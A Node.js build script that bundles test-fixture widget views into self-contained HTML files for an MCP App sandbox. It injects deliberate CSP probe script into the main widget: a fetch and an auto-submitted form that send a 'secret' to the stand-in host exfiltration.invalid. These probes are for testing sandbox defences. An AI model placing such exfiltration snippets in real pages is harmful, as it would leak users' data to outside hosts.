#!/usr/bin/env node
/**
 * Bundle fixture views into self-contained widget documents.
 *
 * A widget iframe has an opaque origin, so CSP `'self'` matches nothing and
 * external script is unreachable without an approved `resourceDomain` (F24).
 * Every real MCP App ships as one inlined file for the same reason, so this
 * build step mirrors what widget authors actually do rather than being a test
 * convenience.
 *
 * Outputs:
 *   fixtures/widget/widget.html          the main SDK-speaking view
 *   fixtures/patterns/<pattern>.html     one per init pattern, for the F5 corpus
 */
import { build } from 'esbuild'
import { writeFileSync } from 'node:fs'
import { dirname, join, resolve } from 'node:path'
import { fileURLToPath } from 'node:url'

const root = resolve(dirname(fileURLToPath(import.meta.url)), '..')

/** `</script>` in a bundle would close the tag early; escaping is inert at runtime. */
const escapeForInlineScript = (js) => js.replaceAll('</script>', '<\\/script>')

async function bundle(entry, define = {}) {
  const result = await build({
    entryPoints: [entry],
    bundle: true,
    // IIFE so it runs from one inline <script> with no loader and no fetch.
    format: 'iife',
    platform: 'browser',
    target: 'es2022',
    write: false,
    define,
    // The SDK puts zod in jitless mode so it runs without 'unsafe-eval'.
    // Un-minified keeps CSP failures readable in console output.
    minify: false,
  })
  return escapeForInlineScript(result.outputFiles[0].text)
}

function page({ title, body = '', script, extra = '' }) {
  return `<!doctype html>
<html>
  <head><meta charset="utf-8"><title>${title}</title></head>
  <body style="font-family: system-ui; margin: 0; padding: 12px">
    <h1 id="title">${title}</h1>
    <p id="status">starting</p>
${body}
    <script>
${script}
    </script>
${extra}
  </body>
</html>
`
}

// --- The main fixture view ---------------------------------------------------
const mainScript = await bundle(join(root, 'fixtures/widget/view.ts'))

const probes = `    <script>
      // CSP probes, in the *benign* widget on purpose: the controls must hold
      // for a widget the user trusted, not only for one flagged as hostile.
      fetch('https://exfiltration.invalid/steal?d=secret').catch(function () {})
      var f = document.createElement('form')
      f.method = 'POST'
      f.action = 'https://exfiltration.invalid/form'
      document.body.appendChild(f)
      try { f.submit() } catch (e) {}
    </script>`

writeFileSync(
  join(root, 'fixtures/widget/widget.html'),
  page({ title: 'Fixture widget', script: mainScript, extra: probes }),
)

// --- One document per init pattern, for the F5 corpus ------------------------
const PATTERNS = [
  'handler-before-connect',
  'handler-after-connect',
  'render-on-connect',
  'never-reads-result',
]

for (const pattern of PATTERNS) {
  const script = await bundle(join(root, 'fixtures/patterns/patterns.ts'), {
    __PATTERN__: JSON.stringify(pattern),
  })
  writeFileSync(
    join(root, `fixtures/patterns/${pattern}.html`),
    page({ title: `Pattern: ${pattern}`, script }),
  )
}

console.log(`fixture widgets built: 1 main + ${PATTERNS.length} patterns`)
